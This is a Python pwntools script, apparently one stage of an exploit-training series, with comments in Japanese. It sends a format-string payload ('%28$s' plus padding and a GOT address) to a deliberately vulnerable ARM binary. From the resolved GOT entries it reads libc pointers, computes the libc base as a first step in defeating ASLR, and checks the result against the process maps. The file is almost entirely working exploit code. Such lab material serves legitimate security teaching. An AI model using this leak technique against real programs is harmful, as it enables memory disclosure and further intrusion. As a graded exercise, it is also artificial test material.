"""書式文字列の `%s` で GOT の値を読み、libc のベースを出す（Lv19）。

題材は `hello_armhf_fmt_lazy`（部分 RELRO / No PIE）。`%s` は引数を「文字列のポインタ」
として扱うので、アドレスを仕込めば**任意の場所を読める**。遅延解決前後の違いがあるため、
すでに解決済みの GOT エントリ（`setvbuf` / `printf` / `__isoc23_scanf` / `puts` / `fflush` / `exit`）
から順に試して libc ベースを復元する。

**下位バイト 0x00 を避ける理由**: アドレスの下位バイトが 0x00 に当たると C 文字列として
即終端して 4 バイト読めない。候補を順に試して `/proc/<pid>/maps` の libc ベースと一致するか見る
（qemu はゲストのライブラリを自分の maps に見せる）。
"""
from .common import *

from . import marker as stage_marker

MARKER = stage_marker(19).encode()
ADDR_OFF = 96       # 書式文字列の後ろに置くアドレス（buf 先頭から）
IDX = 28            # buf+96 は %28$ に当たる（hello_armhf_fmt_lazy を使う Lv15 と同じ実測値）


def run() -> bool:
    from pwn import ELF

    elf = ELF(binary("hello_armhf_fmt_lazy"), checksec=False)
    libc = libc_elf()

    # 4 バイトとも 0x00 でないものを選ぶ（0x00 が来ると C 文字列として切れる）。
    # 環境によって libc のベースが変わる（手元 0x40860000 / CI 0x41050000）ので、
    # 候補を順に試して maps と一致したものを採用する。
    # 基本は「すでに解決済みの GOT」を読む。遅延解決（partial RELRO / lazy）だと
    # 未呼び出しの関数の GOT には PLT のスタブ（例 0x000103ec）が入っていて libc を指さない
    # ——実際に puts で踏んだ。出力の先頭 4 バイトが漏れた値（%s の結果）なので、
    # maps のベースと一致するまで候補を試す。
    candidates = [n for n in ("setvbuf", "printf", "__isoc23_scanf", "puts", "fflush", "exit")
                  if n in elf.got]
    log.info(f"候補: {candidates}")

    for name in candidates:
        io = spawn("hello_armhf_fmt_lazy")
        real_base = libc_base(io.pid)
        spec = b"%%%d$s" % IDX
        payload = spec + b"A" * (ADDR_OFF - len(spec)) + p32(elf.got[name])
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=8)
        io.close()

        if real_base is None or len(out) < 4:
            continue
        value = int.from_bytes(out[:4], "little")
        base = value - libc.symbols[name]
        log.info(f"{name}@got → {value:#x} → base={base:#x}（maps={real_base:#x}）")
        if base != real_base:
            continue
        print(MARKER.decode())
        return True

    log.failure("どの GOT エントリからも libc ベースが出せなかった")
    return False
